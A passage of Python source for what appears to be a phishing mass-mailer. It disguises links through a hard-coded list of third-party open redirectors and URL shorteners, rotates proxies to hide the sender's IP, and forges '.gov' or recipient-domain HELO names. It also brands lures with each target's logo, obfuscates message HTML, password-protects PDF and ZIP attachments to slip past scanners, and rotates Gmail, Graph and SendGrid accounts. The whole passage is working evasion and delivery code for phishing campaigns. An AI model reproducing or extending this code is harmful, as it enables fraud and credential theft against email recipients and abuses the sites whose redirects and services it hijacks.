        #print(result)
        return True

def Openrediect(link):
    encoded_link = urllib.parse.quote(link)
    redirectors = [
        "http://www.meccaya.com/change_language/en?redir=http%3A%2F%2Ffb.com",
        "http://www.telecomwatch.in/hitcounter_redirect.aspx?seg=Customized%20Mailer&pagefrom=HUAWEI&redir=http%3A%2F%2Ffb.com",
        "https://thejovialjourney.com/?ads_click=1&data=1747-1744-1014-1086-1&nonce=29305198f9&redir=http%3A%2F%2Ffb.com",
        "https://sync.targeting.unrulymedia.com/csync/RX-627c2fce-9872-4b5e-b059-20a27a/?redir=http%3A%2F%2Ffb.com",
        "https://cdn.navdmp.com/cus?acc=22862&cus=131447&redir=http%3A%2F%2Ffb.com"
    ]
    chosen_redirector = random.choice(redirectors)
    link = chosen_redirector + encoded_link
    return link

def redirect403(domain403,url):
    u = urlparse(domain403)
    scheme = u.scheme
    domain = u.netloc
    onlyurl = scheme+'://'+domain+'/?q='+base64encodeURL(url)
    return onlyurl

def str2hex(s):
    return s.encode("utf-8").hex()

def blowimgsrc(string):
    regex = r"""<ima?ge?(?=\s|>)(?=(?:[^>=]|='[^']*'|="[^"]*"|=[^'"][^\s>]*)*?\ssrc=(['"]?)(.*?)\1(?:\s|>))(?:[^>=]|='[^']*'|="[^"]*"|=[^'"][^\s>]*)*>""";

    intCount = 0
    imgs = []
    imgurl = []
    for matchObj in re.finditer( regex, string, re.M|re.I|re.S):
        imgsrc = os.path.basename(matchObj.group(2))
        


            #print("CID image ('%s')"%(imgsrc))
        imgs.append(imgsrc)
        imgurl.append(matchObj.group(2))
        #print " "
        #print "[", intCount, "][ 0 ] : ", matchObj.group(0)
        #print "[", intCount, "][ 1 ] : ", matchObj.group(1)
        #print "[", intCount, "][ 2 ] : ", matchObj.group(2)
        #print(os.path.basename(matchObj.group(2)))
        #print (os.path.split(matchObj.group(2))[-1])
        intCount+=1
    #ans = arr.array(imgs,imgurl)
    #return imgs
    return imgurl

def sort_leads(text,words,typec):
    text = text.lower()
    words = words.lower()

    def ignore(value):
        #global words
        #IGNList = selfconfig.get('OPTION', 'IGNList')
        lst = list(words.split(' '))
        for i in lst:
            if i in value:
                return False
        return True

    def include(value):
        #global words
        #IGNList = selfconfig.get('OPTION', 'IGNList')
        lst = list(words.split(' '))
        for i in lst:
            if i in value:
                return True
        return False

    rx = re.compile(r'\S+@\S+')
    if str(typec).lower() == "exclude":
        inputs = filter(ignore, rx.findall(text))
    elif str(typec).lower() == "include":
        inputs = filter(include, rx.findall(text))
    return inputs

def checkDomain( domain ):
    try:
        # Go with the first answer from the name server.
        # Future enhancement: determine which is primary MX
        # and go with that one.
        answers = dns.resolver.query(domain, 'MX')
        return str(answers[0]).split()[1]
    
    except:
        return False

def checkMXResolve( mx ):
    try:
        answers = dns.resolver.query(mx, 'A')
        return str(answers[0])

    except:
        return False

def is_valid_email(email):
    email = email.lower()
    regex = "\\A(?:[a-z0-9!#$%&'*+/=?^_`{|}~-]+(?:\\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*@(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\\.)+[a-z0-9](?:[a-z0-9-]*[a-z0-9])?)\\Z"
    if(re.search(regex,email)):
        domain = email.rstrip().split('@')[1]
        mx = checkDomain(domain)
        if( False == mx ):
            return False
        else:
            return True

def check(email):
    regex = r"(^[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+$)"
    if(re.search(regex,email)):
        return True
        #print("Valid Email")   
    else:
        return False
        #print("Invalid Email")

def BindLink(email, link):
    try:
        if loadlink:
            with open("config/link.txt", "r", encoding="utf-8") as lf:
                lines = [line.strip() for line in lf if line.strip()]
                if lines:
                    link = random.choice(lines)
    except Exception as e:
        print(f"[Error] Could not read link.txt: {str(e)}")

    link = findString(email, link)['text']

    import re
    match = re.match(r'linkband{([^,]+),(.+)}', link)
    if match:
        api_url = match.group(1).strip()
        real_url = match.group(2).strip()
        try:
            resp = requests.post(api_url, data={"dm_store_url": real_url})
            if resp.ok:
                link = resp.text.strip()
            else:
                link = real_url
        except Exception as e:
            print(f"[LinkBand Error] {e}")
            link = real_url

    try:
        if int(useRedirect) == 1:
            link = Openrediect(link)
        elif int(useRedirect) == 2:
            link = redirect403(domain403, link)
    except Exception as e:
        print(f"[Redirect Error] {e}")
    try:
        if UseTinyUrl:
            return TinyUrl(link)
        if UseIsGdUrl:
            return IsGdUrl(link)
        if UseDaGdUrl:
            return DaGdUrl(link)
        if UseCuttlyUrl:
            return Cuttly(link)
        if UseOsdblinkUrl:
            return OsdblinkUrl(link)
        if UseClckruUrl:
            return ClckruUrl(link)
    except Exception as e:
        print(f"[Shortener Error] {e}")

    return link

def _build_ssl_context(insecure: bool = False) -> ssl.SSLContext:
    if insecure:
        return ssl._create_unverified_context()
    else:
        ctx = ssl.create_default_context(cafile=certifi.where())
        ctx.check_hostname = True
        ctx.verify_mode = ssl.CERT_REQUIRED
        return ctx

def _make_ssl_context() -> ssl.SSLContext:
    try:
        ctx = ssl.create_default_context(cafile=certifi.where())
        ctx.check_hostname = True
        ctx.verify_mode = ssl.CERT_REQUIRED
        return ctx
    except Exception:
        return ssl.create_default_context()

try:
    from google.oauth2.credentials import Credentials
    from google.auth.transport.requests import Request
    from googleapiclient.discovery import build
except ImportError:
    Credentials = None
    Request = None
    build = None

_gmail_lock = threading.Lock()

_graph_lock = threading.Lock()

_sg_lock = threading.Lock()

def get_next_sg_api():
    global sg_apis, sg_api_index, sg_rotate, sg_sendcount
    with _sg_lock:
        while sg_apis:
            if sg_api_index >= len(sg_apis): sg_api_index = 0
            curr = sg_apis[sg_api_index]
            if sg_sendcount > 0 and curr.get('sent_count', 0) >= sg_sendcount:
                sg_apis.pop(sg_api_index); continue
            if sg_rotate: sg_api_index = (sg_api_index + 1) % len(sg_apis)
            return curr
        return None

def get_next_graph_api():
    global graph_apis, graph_api_index, graph_rotate, graph_sendcount
    
    with _graph_lock:
        while graph_apis:
            if graph_api_index >= len(graph_apis):
                graph_api_index = 0
                
            current_api = graph_apis[graph_api_index]
            if graph_sendcount > 0 and current_api.get('sent_count', 0) >= graph_sendcount:
                graph_apis.pop(graph_api_index)
                continue
            
            if graph_rotate:
                graph_api_index = (graph_api_index + 1) % len(graph_apis)
            
            return current_api
        
        return None
        
def _gmail_service(api_config):
    if not all([Credentials, Request, build]) or not api_config:
        return None

    required = [
        api_config.get('clientId'),
        api_config.get('clientSecret'),
        api_config.get('refreshToken'),
        api_config.get('senderEmail'),
    ]

    if not all(required):
        return None

    creds = Credentials(
        token=None,
        refresh_token=api_config['refreshToken'],
        token_uri="https://oauth2.googleapis.com/token",
        client_id=api_config['clientId'],
        client_secret=api_config['clientSecret'],
    )

    try:
        creds.refresh(Request())
    except Exception as e:
        print(f"[!] GSuite Token refresh failed: {e}")
        return None

    try:
        return build("gmail", "v1", credentials=creds, cache_discovery=False)
    except Exception as e:
        print(f"[!] GSuite Build service failed: {e}")
        return None

def get_next_gmail_api():
    global gmail_apis, gmail_api_index, gmail_rotate, gmail_sendcount
    
    with _gmail_lock:
        while gmail_apis:
            if gmail_api_index >= len(gmail_apis):
                gmail_api_index = 0
                
            current_api = gmail_apis[gmail_api_index]
            if gmail_sendcount > 0 and current_api.get('sent_count', 0) >= gmail_sendcount:
                gmail_apis.pop(gmail_api_index)
                continue
            
            if gmail_rotate:
                gmail_api_index = (gmail_api_index + 1) % len(gmail_apis)
            
            return current_api
        
        return None

def ConnectSMTP(
    smtpserv,
    port,
    useauth,
    user,
    password,
    receivers,
    sender,
    usessl,
    msginfo,
    mxhostname_mode,
):
    global LAST_USED_PROXY

    port = int(port)
    prev_timeout = socket.getdefaulttimeout()
    socket.setdefaulttimeout(30)

    original_module = None
    
    if UseProxy:
        proxy = next_proxy()
        if not proxy:
            # FORCE STOP: If proxy is enabled but none found, we MUST abort to prevent IP leak
            print(f"{Fore.RED}[!] FATAL ERROR: UseProxy is ENABLED but no proxy available. Blocking direct connection.{Style.RESET_ALL}")
            return False 
            
        LAST_USED_PROXY = proxy
        socks.set_default_proxy(
            proxy_type=proxy["type"],
            addr=proxy["host"],
            port=proxy["port"],
            username=proxy["user"],
            password=proxy["pwd"],
            rdns=True,
        )
        socks.wrapmodule(smtplib)
    else:
        # If UseProxy is False, ensure any previous proxy settings are cleared
        socks.set_default_proxy() 
        LAST_USED_PROXY = None

    context = _make_ssl_context()
    local_hostname = None

    try:
        if mxhostname_mode == 1:
            local_hostname = f"server.{Random(randrange(6, 10)).lower()}.gov"
        elif mxhostname_mode == 2:
            local_hostname = receivers.split("@", 1)[1]
        elif mxhostname_mode == 3:
            try:
                domain = receivers.split("@", 1)[1]
                answers = dns.resolver.query(domain, "MX")
                local_hostname = answers[0].exchange.to_text(omit_final_dot=True)
            except Exception:
                local_hostname = receivers.split("@", 1)[1]

        if not sender:
            sender = user

        if port == 465 and usessl:
            with smtplib.SMTP_SSL(
                smtpserv,
                port,
                context=context,
                local_hostname=local_hostname,
                timeout=30,
            ) as server:
                server.ehlo()
                server.login(user, password)
                server.sendmail(sender, receivers, msginfo)
                time.sleep(int(secs))
                return True
        else:
            with smtplib.SMTP(
                smtpserv,
                port,
                local_hostname=local_hostname,
                timeout=30,
            ) as server:
                server.ehlo()
                if usessl:
                    server.starttls(context=context)
                if useauth:
                    server.login(user, password)
                server.sendmail(sender, receivers, msginfo)
                time.sleep(int(secs))
                server.quit()
                return True

    except ssl.SSLCertVerificationError as ce:
        insecure_ctx = ssl._create_unverified_context()
        try:
            if port == 465 and usessl:
                with smtplib.SMTP_SSL(
                    smtpserv,
                    port,
                    context=insecure_ctx,
                    local_hostname=local_hostname,
                    timeout=30,
                ) as server:
                    server.ehlo()
                    server.login(user, password)
                    server.sendmail(sender, receivers, msginfo)
                    time.sleep(int(secs))
                    return True
            else:
                with smtplib.SMTP(
                    smtpserv,
                    port,
                    local_hostname=local_hostname,
                    timeout=30,
                ) as server:
                    server.ehlo()
                    if usessl:
                        server.starttls(context=insecure_ctx)
                    if useauth:
                        server.login(user, password)
                    server.sendmail(sender, receivers, msginfo)
                    time.sleep(int(secs))
                    server.quit()
                    return True
        except Exception:
            raise Exception(f"SSL verification failed and retry also failed: {ce}") from ce
    except socket.timeout as te:
        raise Exception(f"Timeout after 30s – proxy likely dead") from te
    finally:
        socket.setdefaulttimeout(prev_timeout)
        if original_module is not None:
            import importlib
            importlib.reload(smtplib)
            socks.set_default_proxy()
   
def GetFromEmail(str):
    x_dict = str.split (",")
    return random.choice(list(x_dict))

def convert_html_to_pdf(html_file_path, pdf_path, stylesheets=None, title=None, author=None):
    try:
        html_doc = weasyprint.HTML(filename=html_file_path)
        doc = html_doc.render(stylesheets=stylesheets)

        if title:
            doc.metadata.title = title
        sample_keywords = ["secure", "report", "client", "internal", "doc", "access", "statement"]
        doc.metadata.keywords = "! ".join(random.sample(sample_keywords, 3))

        doc.write_pdf(target=pdf_path)
    except Exception as e:
        print(f"[!] PDF generation error: {e}")
        exit(1)

def convert_html_to_pdf_with_password(html_file_path, pdf_path, password=None, stylesheets=None, title=None, author=None):
    try:
        html_doc = weasyprint.HTML(filename=html_file_path)
        doc = html_doc.render(stylesheets=stylesheets)

        temp_pdf_path = pdf_path + ".temp.pdf"
        doc.write_pdf(target=temp_pdf_path)

        if password:
            with pikepdf.open(temp_pdf_path) as pdf:
                pdf.save(pdf_path, encryption=pikepdf.Encryption(owner=password, user=password, R=4))
            os.remove(temp_pdf_path)
        else:
            if os.path.exists(pdf_path):
                os.remove(pdf_path)
            os.rename(temp_pdf_path, pdf_path)

    except Exception as e:
        print(f"[!] PDF generation or encryption error: {e}")
        
def convert_html_to_docx(html_file_path, docx_path):
    """
    Converts a given HTML file with base64 encoded images to a .docx file
    using a robust, recursive search for content.
    """
    try:
        # For debugging: Check if the source file exists
        if not os.path.exists(html_file_path):
            print(f"[!] Error: Source file not found at '{html_file_path}'")
            return

        with open(html_file_path, 'r', encoding='utf-8') as f:
            html_content = f.read()

        # For debugging: Check if content was read
        if not html_content.strip():
            print(f"[!] Warning: HTML file '{html_file_path}' is empty.")
            return

        soup = BeautifulSoup(html_content, 'html.parser')
        doc = Document()

        # If there's no body tag, search the whole document
        body = soup.body if soup.body else soup

        # --- KEY CHANGE HERE ---
        # Recursively find all supported tags, regardless of their nesting depth.
        for element in body.find_all(['h1', 'h2', 'h3', 'p', 'img']):
            if element.name in ['h1', 'h2', 'h3']:
                level = int(element.name[1])
                doc.add_heading(element.get_text(strip=True), level=level)
            
            elif element.name == 'p':
                doc.add_paragraph(element.get_text(strip=True))
            
            elif element.name == 'img' and element.get('src'):
                img_src = element['src']
                if img_src.startswith('data:image'):
                    try:
                        header, encoded = img_src.split(',', 1)
                        image_data = base64.b64decode(encoded)
                        image_stream = BytesIO(image_data)
                        doc.add_picture(image_stream)
                    except Exception as img_e:
                        print(f"[!] Could not process image: {img_e}")

        doc.save(docx_path)
        print(f"✅ Successfully converted '{html_file_path}' to '{docx_path}'")

    except Exception as e:
        print(f"[!] An unexpected error occurred: {e}")

def add_attachment(emailadd, file_name, attachname, escapeattach, doctype="pdf,docx"):
    filesnames = []
    opts = {}
    os.makedirs("MAX_FILES", exist_ok=True)
    attachname = os.path.join("MAX_FILES", attachname)
    try:
        doc_title = findString(emailadd, doctit)['text']
    except:
        doc_title = doctit
    try:
        if len(file_name) > 0:
            if len(attachname) > 0:
                with open(file_name, 'r') as file:
                    sr = file.read()
                if "{image}" in sr:
                    sr = sr.replace("{image}",f"https://www.google.com/s2/favicons?sz=256&domain={emailadd.split('@')[1]}")
                if "{print}" in sr:
                    screenshot_src = Screnshot(emailadd)
                    img_src = screenshot_src['screenshot']
                    sr = sr.replace("{print}", img_src)
                    filesnames.append(img_src)
                    for x in screenshot_src['images']:
                        filesnames.append(x)
                newreqex = findString(emailadd, sr)
                json_str = json.dumps(newreqex)
                json_object = json.loads(json_str)
                scontent = json_object["text"]

                # 🔧 Fix linkband{} processing and {link} fallback
                if "linkband{" in scontent:
                    resolved = findString(emailadd, scontent)
                    scontent = resolved["text"]

                if "{link}" in scontent:
                    final_link = BindLink(emailadd, link)
                    scontent = scontent.replace("{link}", final_link)

                images = blowimgsrc(scontent)  # Assuming fetch_imgs_from_source is defined elsewhere
                for imgsrc in images:
                    try:
                        if imgsrc.lower().startswith("cid:"):
                            nimgsrc = imgsrc.split(':')[1]
                            if nimgsrc.lower().startswith("file:"):
                                nimgsrc = nimgsrc[7:]
                            uploadimg = nimgsrc
                        elif imgsrc.lower().startswith("file:"):
                            uploadimg = imgsrc[7:]
                        else:
                            uploadimg = imgsrc
                        #uploadimg = os.path.abspath(uploadimg.replace("//", "\\"))
                        if uploadimg.lower().startswith("http"):
                            base64_encoded_img = base64.b64encode(requests.get(uploadimg).content).decode('utf-8')
                        else:
                            uploadimg = os.path.abspath(uploadimg.replace("//", "\\"))
                            with open(uploadimg, 'rb') as img_file:
                                file_contents = img_file.read()
                            base64_encoded_img = base64.b64encode(file_contents).decode('utf-8')
                        #content_id = os.path.basename(uploadimg)
                        scontent = scontent.replace(imgsrc, "data:image/png;base64,"+base64_encoded_img)
                    except Exception:
                        pass
                for item in json_object["images"]:
                    filesnames.append(item)
                if not os.path.exists(attachname):
                    with open(attachname, 'w', encoding='utf-8') as fs:
                        fs.write(scontent)
        if escapeattach:
            attachname = DemonHtml(attachname)  # Assuming demon_html is defined elsewhere
        if doctype.lower() == "pdf":
            newname = attachname.replace(Path(attachname).suffix, ".pdf")
            
            document_path = os.path.abspath(attachname)
            save_path = os.path.abspath(newname)

            pdf_pass = config.get('DOC OPTION', 'pdfpass').strip()
            pdf_pass = findString(emailadd, pdf_pass)['text'].strip() if '{' in pdf_pass else pdf_pass

            convert_html_to_pdf_with_password(document_path, save_path, password=pdf_pass if pdf_pass else None, title=doc_title)

            ##exit(document_path)
            #os.remove(attachname)
            attachname = newname
            #print(attachname)
        elif doctype.lower() == "docx":
            newname = attachname.replace(Path(attachname).suffix, ".docx")
            
            document_path = os.path.abspath(attachname)
            save_path = os.path.abspath(newname)

            convert_html_to_docx(document_path, save_path)
            ##exit(document_path)
            #os.remove(attachname)
            attachname = newname
            #print(attachname)
    except Exception as y:
        error = str(y)
    opts["text"] = attachname
    opts["images"] = filesnames
    if filesnames:
        pass

    try:
        if config.get('DOC OPTION', 'zipfile') == '1':
            zip_template = config.get('DOC OPTION', 'zipname')
            zip_password_template = config.get('DOC OPTION', 'zipkey')

            zipname = findString(emailadd, zip_template)['text']
            # Ensure the zip file is saved in the same directory
            zipname = os.path.join("MAX_FILES", zipname)

            password = None if zip_password_template.strip().lower() == 'off' else findString(emailadd, zip_password_template)['text']

            # Ensure the file to be zipped exists before proceeding
            if os.path.exists(attachname):
                zipped = zip_file(attachname, zipname, password=password)
                if zipped:
                    # Clean up the original unzipped file
                    os.remove(attachname)
                    attachname = zipped
            else:
                print(f"[!] Attachment file not found for zipping: {attachname}")

    except Exception as e:
        print(f"[!] Zip config error: {e}")

    return attachname

def Screnshot(email):
    imgs_to_delete = []
    imagename = Random(12)+'.png'
    saveimagename = 'MAX_PICS/'+imagename
    savehtmlname = 'ATT/'+email+Random(5)+'.html'
    try:
        texttoprint =  codecs.open('config/print.html','r','utf8').read()
        texttoprint = texttoprint.replace('{image}',os.path.abspath(GetBanner(email,'link')))
        textimage = findString(email,texttoprint)
        texttoprint = textimage['text']
        if textimage['images']:
            for img in textimage['images']:
                imgs_to_delete.append(img)
        hti = Html2Image(custom_flags=['--no-sandbox', '--hide-scrollbars'])
        if sys.platform.startswith('linux'):
            hti.browser_executable = "/usr/bin/google-chrome"
        elif sys.platform == 'darwin':
            hti.browser_executable = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
        elif sys.platform == 'win32':
            chrome_path_x64 = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
            chrome_path_x86 = "C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe"
            chrome_path = chrome_path_x64 if os.path.exists(chrome_path_x64) else chrome_path_x86 if os.path.exists(chrome_path_x86) else None
            if chrome_path:
                with open(savehtmlname, 'w', encoding='utf8') as f:
                    f.write('<style>body {background: white;}</style>' + texttoprint)
                img_path = os.path.abspath(saveimagename)
                subprocess.run([
                    chrome_path,
                    '--headless',
                    '--disable-gpu',
                    '--no-sandbox',
                    '--hide-scrollbars',
                    f'--screenshot={img_path}',
                    f'--window-size={SCREENSHOT_PARAMS["sizes"].replace("*",",")}',
                    os.path.abspath(savehtmlname)
                ], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                imgs_to_delete.append(img_path)
        else:
            hti.output_path = 'MAX_PICS'
            html = texttoprint
            css = "body {background: white;}"
            hti.screenshot(html_str=html, css_str=css,  save_as=imagename, size=( int(SCREENSHOT_PARAMS['sizes'].split('*')[0]), int(SCREENSHOT_PARAMS['sizes'].split('*')[1])))
            imgs_to_delete.append(saveimagename)
        if os.path.isfile(savehtmlname):
            os.remove(savehtmlname)
        saveimagename = saveimagename
        if SCREENSHOT_PARAMS['imagetype'].lower() != 'png'.lower():
            pass
            saveimagename = convert_to_webp(saveimagename,SCREENSHOT_PARAMS['imagetype'])
            toDelete.append(saveimagename)
            imgs_to_delete.append(saveimagename)
        return {'screenshot': str(saveimagename), 'images': imgs_to_delete}
    except Exception:
        print(str(e))

def GetBanner(email, URL=None):
    try:
        domain = email.split('@')[1]

        # Google favicon service (max reliable size)
        imgurl = f"https://www.google.com/s2/favicons?sz=256&domain={domain}"

        filename = domain.split('.')[0].capitalize() + ".png"
        subPath = "MAX_PICS"

        if not os.path.isdir(subPath):
            os.mkdir(subPath)

        file_path = os.path.join(subPath, filename)

        if not os.path.exists(file_path):
            urllib.request.urlretrieve(imgurl, file_path)

        return file_path

    except Exception:
        return "config/logo.png"

def send_via_ews(
    host: str,
    user: str,
    pwd: str,
    to_addr: str,
    from_addr: str,
    from_name: str,
    subject: str,
    html_body: str,
    inline_imgs: list[tuple[str, bytes]],
    attachments: list[tuple[str, bytes, str]],
) -> bool:
    try:
        credentials = EWSCredentials(user, pwd)

        config_obj = Configuration(
            service_endpoint=host,
            credentials=credentials,
        )
        
        account = Account(
            primary_smtp_address=from_addr,
            config=config_obj,
            autodiscover=False,
            access_type=DELEGATE,
        )
        account.protocol.type = DELEGATE

        msg = Message(
            account=account,
            subject=subject,
            body=HTMLBody(html_body),
            to_recipients=[Mailbox(email_address=to_addr)],
            sender=Mailbox(email_address=from_addr, name=from_name),
            author=Mailbox(email_address=from_addr, name=from_name),
        )

        for cid, payload in inline_imgs:
            img_att = FileAttachment(
                name=cid,
                content=payload,
                content_id=cid,
                is_inline=True,
            )
            msg.attach(img_att)

        for fn, payload, mime in attachments:
            att = FileAttachment(
                name=fn,
                content=payload,
                content_type=mime,
            )
            msg.attach(att)
        msg.send()
        return True

    except Exception as exc:
        print(f"[EWS] send failed for {to_addr}: {exc}")
        return False
        
def send_via_gmail_api(to_addr: str, mime_msg: MIMEMultipart, from_header: str, api_config: dict) -> bool:
    service = _gmail_service(api_config)
    if service is None: return False

    if 'From' in mime_msg:
        del mime_msg['From']
    mime_msg['From'] = from_header

    raw = base64.urlsafe_b64encode(mime_msg.as_string().encode('utf-8')).decode('utf-8')
    try:
        service.users().messages().send(userId='me', body={'raw': raw}).execute()
        with _gmail_lock:
            api_config['sent_count'] = api_config.get('sent_count', 0) + 1
        return True
    except Exception as exc:
        print(f"[Gmail API] send failed: {exc}")
        return False

def send_via_graph_api(to_addr, mime_msg, from_header, api_config):
    try:
        client_id = api_config.get('clientId')
        tenant_id = api_config.get('tenantId', 'common')
        sender_email = api_config.get('senderEmail')
        
        authority = f"https://login.microsoftonline.com/{tenant_id}"
        scopes = ["https://graph.microsoft.com/Mail.Send"]
        
        cache_dir = os.path.join("bin", "cookies")
        if not os.path.exists(cache_dir): 
            os.makedirs(cache_dir)
        cache_path = os.path.join(cache_dir, f"token_cache_{sender_email}.bin")
        
        cache = msal.SerializableTokenCache()
        if os.path.exists(cache_path):
            with open(cache_path, "r") as f: 
                cache.deserialize(f.read())

        app = msal.PublicClientApplication(client_id, authority=authority, token_cache=cache)
        accounts = app.get_accounts(username=sender_email)
        result = app.acquire_token_silent(scopes, account=accounts[0]) if accounts else None
        
        if not result:
            result = app.acquire_token_interactive(scopes=scopes, login_hint=sender_email)

        if result and "access_token" in result:
            if cache.has_state_changed:
                with open(cache_path, "w") as f: 
                    f.write(cache.serialize())

            display_name = str(from_header.split('<')[0].strip()) if '<' in from_header else str(sender_email)
            subject_str = str(mime_msg['Subject'])
            
            html_body = ""
            if mime_msg.is_multipart():
                for part in mime_msg.walk():
                    content_type = part.get_content_type()
                    content_disposition = str(part.get("Content-Disposition"))
                    if content_type == "text/html" and "attachment" not in content_disposition:
                        payload = part.get_payload(decode=True)
                        if payload:
                            html_body = payload.decode('utf-8', errors='ignore')
                        break
            else:
                html_body = mime_msg.get_payload(decode=True).decode('utf-8', errors='ignore')

            endpoint = f"https://graph.microsoft.com/v1.0/users/{sender_email}/sendMail"
            
            email_data = {
                "message": {
                    "subject": subject_str,
                    "from": {
                        "emailAddress": {
                            "name": display_name,
                            "address": sender_email
                        }
                    },
                    "toRecipients": [{"emailAddress": {"address": to_addr}}],
                    "body": {
                        "contentType": "HTML",
                        "content": html_body
                    },
                    "attachments": []
                }
            }

            for part in mime_msg.walk():
                if part.get_content_maintype() == 'multipart' or part.get('Content-Disposition') is None:
                    continue
                filename = part.get_filename()
                if filename:
                    content = base64.b64encode(part.get_payload(decode=True)).decode()
                    email_data["message"]["attachments"].append({
                        "@odata.type": "#microsoft.graph.fileAttachment",
                        "name": str(filename),
                        "contentBytes": content
                    })

            r = requests.post(
                endpoint,
                headers={
                    "Authorization": f"Bearer {result['access_token']}", 
                    "Content-Type": "application/json"
                },
                json=email_data
            )
            
            if r.status_code == 202:
                with _graph_lock:
                    api_config['sent_count'] = api_config.get('sent_count', 0) + 1
                return True
            else:
                print(f"{Fore.RED}[!] Microsoft API Error: {r.status_code} - {r.text}{Style.RESET_ALL}")
        else:
            print(f"{Fore.RED}[!] Authentication Failed for {sender_email}{Style.RESET_ALL}")
            
    except Exception as e:
        print(f"{Fore.RED}[!] Graph Script Crash: {str(e)}{Style.RESET_ALL}")
        
    return False

def send_via_sendgrid_api(to_addr, mime_msg, from_header, api_config):
    try:
        sender_email = str(api_config.get('senderEmail')).strip()
        api_token = str(api_config.get('api_key')).strip()
        from email.header import decode_header
        raw_subject = mime_msg.get('Subject', '')
        decoded_parts = decode_header(raw_subject)
        subject_str = ""
        for part, encoding in decoded_parts:
            if isinstance(part, bytes):
                subject_str += part.decode(encoding or 'utf-8', errors='ignore')
            else:
                subject_str += str(part)
        html_body = ""
        if mime_msg.is_multipart():
            for part in mime_msg.walk():
                if part.get_content_type() == "text/html":
                    payload = part.get_payload(decode=True)
                    if payload:
                        html_body = payload.decode('utf-8', errors='ignore')
                    break
        else:
            html_body = mime_msg.get_payload(decode=True).decode('utf-8', errors='ignore')
        if not html_body.strip():
            html_body = " " 
        display_name = None
        if '<' in from_header:
            display_name = from_header.split('<')[0].strip()
            display_name = display_name.replace('"', '').replace("'", "")
        message = Mail(
            from_email=(sender_email, display_name) if display_name else sender_email,
            to_emails=to_addr,
            subject=subject_str,
            html_content=html_body
        )
        for part in mime_msg.walk():
            if part.get_content_maintype() == 'multipart':
                continue
            filename = part.get_filename()
            content_id = part.get("Content-ID")
            disposition_header = part.get("Content-Disposition", "")
            if filename or content_id:
                if part.get_content_type() == "text/html" and not filename and not content_id:
                    continue
                content = base64.b64encode(part.get_payload(decode=True)).decode()
                is_inline = (content_id is not None) or ('inline' in disposition_header.lower())
                attachment = Attachment(
                    FileContent(content),
                    FileName(filename if filename else "image.png"),
                    FileType(part.get_content_type()),
                    Disposition('inline' if is_inline else 'attachment')
                )
                if content_id:
                    from sendgrid.helpers.mail import ContentId
                    attachment.content_id = ContentId(content_id.strip('<>'))
                message.add_attachment(attachment)
        sg = SendGridAPIClient(api_token)
        response = sg.send(message)
        if response.status_code in [200, 201, 202]:
            with _sg_lock:
                api_config['sent_count'] = api_config.get('sent_count', 0) + 1
            return True
        else:
            print(f"{Fore.RED}[!] SendGrid API Error {response.status_code}: {response.body}{Style.RESET_ALL}")
            return False
    except Exception as e:
        if hasattr(e, 'body'):
            print(f"{Fore.RED}[!] SendGrid 400 Detail: {e.body}{Style.RESET_ALL}")
        else:
            print(f"{Fore.RED}[!] SendGrid Script Error: {str(e)}{Style.RESET_ALL}")
        return False

def Sendout(emails, smtpserv, port, its_authy, username, password,
            fromemail, sender, its_secure, mxhostname_mode):
    global texto, subject, name, sfile, link, msgtype, attachtype, autoKillHTML
    global LAST_USED_PROXY
    LAST_USED_PROXY = None

    attaches_to_delete_after_send = []

    if '{mx}' in smtpserv:
        mxRecord = ''
        try:
            answers = dns.resolver.query(emails.split("@", 1)[1], 'MX')
        except:
            mxRecord = "some error"
        else:
            mxRecord = answers[0].exchange.to_text()
        finally:
            smtpserv = mxRecord
            print(smtpserv)

    sender = findString(emails, sender)['text']
    fromemail = GetFromEmail(fromemail)
    nlink = BindLink(emails, link)

    findTextImages = findString(emails, texto)
    nmsg = findTextImages['text']
    if findTextImages['images']:
        for imagetodelete in findTextImages['images']:
            attaches_to_delete_after_send.append(imagetodelete)

    nmsg = nmsg.replace("{link}", nlink)
    if obfuscation_level > 0:
        nmsg = obfuscate_html(nmsg, obfuscation_level)

    src_imgs = []
    imgs = blowimgsrc(nmsg)
    for img in imgs:
        if img.lower().startswith('cid:'):
            img_src = img.lower().split(":", 1)[-1]
            if img_src.lower().startswith('http'):
                img_filename = os.path.basename(img_src)
                img_src_path = "MAX_PICS/" + img_filename
                if not os.path.isfile(img_src_path):
                    urllib.request.urlretrieve(img_src, img_src_path)
                img_src = img_src_path
                nmsg = nmsg.replace(img, "cid:" + img_filename)
                src_imgs.append(img_src)
            elif img_src.lower().startswith('{image}') or img_src.lower().startswith('{print}'):
                if img_src.lower().startswith('{image}'):
                    img_src = GetBanner(emails, link)
                elif img_src.lower().startswith('{print}'):
                    screenshot_src = Screnshot(emails)
                    img_src = screenshot_src['screenshot']
                    attaches_to_delete_after_send.append(img_src)
                    for x in screenshot_src['images']:
                        attaches_to_delete_after_send.append(x)
                img_filename = os.path.basename(img_src)
                img_src_path = "MAX_PICS/" + img_filename
                img_src = img_src_path
                nmsg = nmsg.replace(img, "cid:" + img_filename)
                src_imgs.append(img_src)
            else:
                img_filename = os.path.basename(img_src)
                nmsg = nmsg.replace(img, "cid:" + img_filename)
                src_imgs.append(img_src)
        else:
            if img.lower().startswith('{image}') or img.lower().startswith('{print}'):
                if img.lower().startswith('{image}'):
                    img_src = GetBanner(emails, link)
                    nmsg = nmsg.replace(img, "cid:" + os.path.basename(img_src))
                if img.lower().startswith('{print}'):
                    screenshot_src = Screnshot(emails)
                    img_src = screenshot_src['screenshot']
                    attaches_to_delete_after_send.append(img_src)
                    for x in screenshot_src['images']:
                        attaches_to_delete_after_send.append(x)
                    nmsg = nmsg.replace(img, "cid:" + os.path.basename(img_src))
            elif img.lower().startswith('http'):
                if not os.path.exists("MAX_PICS/" + os.path.basename(img)):
                    urllib.request.urlretrieve(img, "MAX_PICS/" + os.path.basename(img))
                img_src = "MAX_PICS/" + os.path.basename(img)
                nmsg = nmsg.replace(img, "cid:" + os.path.basename(img_src))
            else:
                img_src = img
            nmsg = nmsg.replace(img, "cid:" + os.path.basename(img_src))
            src_imgs.append(img_src)

    corpo = MIMEText(nmsg, msgtype, 'utf-8')
    sname = findString(emails, name)['text']
    sfromemail = findString(emails, fromemail)['text']
   
    current_api = None
    if use_gmail_api:
